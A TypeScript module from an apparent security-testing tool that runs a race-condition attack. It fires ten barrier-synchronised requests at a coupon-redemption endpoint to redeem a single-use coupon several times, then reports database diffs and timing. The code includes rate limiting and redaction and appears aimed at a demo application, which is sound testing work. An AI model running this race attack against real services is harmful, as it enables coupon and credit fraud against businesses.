import crypto from 'node:crypto';
import {
  safeTargetFetch,
  redactHeaders,
  redactString,
  SlidingWindowRateLimiter,
  type DbDiffRow,
  type WaterfallEntry,
  type InvariantTick,
} from '../shared/index.ts';

export interface AttackExecutionResult {
  vulnId: 'VULN-01' | 'VULN-02' | 'VULN-03';
  exploited: boolean;
  measuredTitle: string;
  summary: string;
  dbDiff: DbDiffRow[];
  waterfall: WaterfallEntry[];
  ticks: InvariantTick[];
  avgLatencyMs: number;
  beforeSnapshot: Record<string, unknown>;
  afterSnapshot: Record<string, unknown>;
}

export async function runRaceBreaker(
  runId: string,
  invariantId: string,
  targetUrl: string,
  onTick?: (tick: InvariantTick) => void
): Promise<AttackExecutionResult> {
  const base = new URL(targetUrl).origin;
  const limiter = new SlidingWindowRateLimiter(30, 1000);
  const beforeRes = await safeTargetFetch(`${base}/api/state`);
  const beforeSnapshot = (await beforeRes.json()) as Record<string, unknown>;

  const beforeCoupons = (beforeSnapshot.coupons as Array<{ code: string; used_count: number; max_uses: number }>) || [];
  const beforeCoupon = beforeCoupons.find((c) => c.code === 'WELCOME20') || { code: 'WELCOME20', used_count: 0, max_uses: 1 };
  const beforeUsers = (beforeSnapshot.users as Array<{ id: string; credit_balance: number }>) || [];
  const beforeAlice = beforeUsers.find((u) => u.id === 'user-alice') || { id: 'user-alice', credit_balance: 0 };

  const concurrency = 10;
  const attackStart = performance.now();
  let releaseBarrier!: () => void;
  const barrier = new Promise<void>((resolve) => {
    releaseBarrier = resolve;
  });

  const waterfall: WaterfallEntry[] = [];
  const ticks: InvariantTick[] = [];

  const workers = Array.from({ length: concurrency }, async (_, idx) => {
    await limiter.acquire();
    await barrier;
    const reqStart = performance.now();
    const res = await safeTargetFetch(`${base}/api/coupons/redeem`, {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
        'x-user-id': 'user-alice',
      },
      body: JSON.stringify({ couponCode: 'WELCOME20', userId: 'user-alice', orderId: 'ord-alice-101' }),
    });
    const latencyMs = Math.round((performance.now() - reqStart) * 100) / 100;
    const bodyText = redactString(await res.text());
    const startOffsetMs = Math.round((reqStart - attackStart) * 100) / 100;

    waterfall.push({
      id: `wf-race-${idx}`,
      method: 'POST',
      url: '/api/coupons/redeem',
      status: res.status,
      startOffsetMs,
      durationMs: latencyMs,
      requestHeaders: redactHeaders({ 'Content-Type': 'application/json', 'x-user-id': 'user-alice' }),
      responsePreview: bodyText.slice(0, 200),
      actor: `race-worker-${idx + 1}`,
    });

    const tick: InvariantTick = {
      id: `tick-${crypto.randomUUID().slice(0, 8)}`,
      runId,
      invariantId,
      timestampMs: Date.now(),
      offsetRatio: Math.min(0.95, 0.12 + (idx / concurrency) * 0.72),
      method: 'POST',
      path: '/api/coupons/redeem',
      statusCode: res.status,
      latencyMs,
      outcome: res.status === 200 && idx > 0 ? 'violation' : res.status === 200 ? 'ok' : 'blocked',
      label: `#${idx + 1} (${res.status})`,
    };
    ticks.push(tick);
    onTick?.(tick);
    return res.status;
  });

  // Release all 10 requests simultaneously behind the barrier
  await new Promise((r) => setTimeout(r, 15));
  releaseBarrier();
  const statuses = await Promise.all(workers);

  const afterRes = await safeTargetFetch(`${base}/api/state`);
  const afterSnapshot = (await afterRes.json()) as Record<string, unknown>;
  const afterCoupons = (afterSnapshot.coupons as Array<{ code: string; used_count: number; max_uses: number }>) || [];
  const afterCoupon = afterCoupons.find((c) => c.code === 'WELCOME20') || { code: 'WELCOME20', used_count: 0, max_uses: 1 };
  const afterUsers = (afterSnapshot.users as Array<{ id: string; credit_balance: number }>) || [];
  const afterAlice = afterUsers.find((u) => u.id === 'user-alice') || { id: 'user-alice', credit_balance: 0 };

  const okCount = statuses.filter((s) => s === 200).length;
  const exploited = afterCoupon.used_count > afterCoupon.max_uses || okCount > afterCoupon.max_uses;

  const dbDiff: DbDiffRow[] = [
    {
      table: 'coupons',
      key: 'WELCOME20',
      before: { used_count: beforeCoupon.used_count, max_uses: beforeCoupon.max_uses },
      after: { used_count: afterCoupon.used_count, max_uses: afterCoupon.max_uses },
    },
    {
      table: 'users',
      key: 'user-alice',
      before: { credit_balance: beforeAlice.credit_balance },
      after: { credit_balance: afterAlice.credit_balance },
    },
  ];

  const avgLatencyMs =
    ticks.length > 0 ? Math.round((ticks.reduce((s, t) => s + t.latencyMs, 0) / ticks.length) * 100) / 100 : 0;

  return {
    vulnId: 'VULN-01',
    exploited,
    measuredTitle: exploited
      ? `Coupon redeemed ${afterCoupon.used_count} times on limit of ${afterCoupon.max_uses}`
      : `Coupon limit enforced (${afterCoupon.used_count}/${afterCoupon.max_uses}) under 10 concurrent requests`,
    summary: exploited
      ? `10 concurrent POST /api/coupons/redeem requests bypassed the single-use check; WELCOME20 used_count rose from ${beforeCoupon.used_count} to ${afterCoupon.used_count} and Alice's balance grew from $${beforeAlice.credit_balance.toFixed(2)} to $${afterAlice.credit_balance.toFixed(2)}.`
      : `10 concurrent POST /api/coupons/redeem requests produced ${okCount} accepted redemption and ${concurrency - okCount} rejected conflicts.`,
    dbDiff,
    waterfall: waterfall.sort((a, b) => a.startOffsetMs - b.startOffsetMs),
    ticks,
    avgLatencyMs,
    beforeSnapshot,
    afterSnapshot,
  };
}
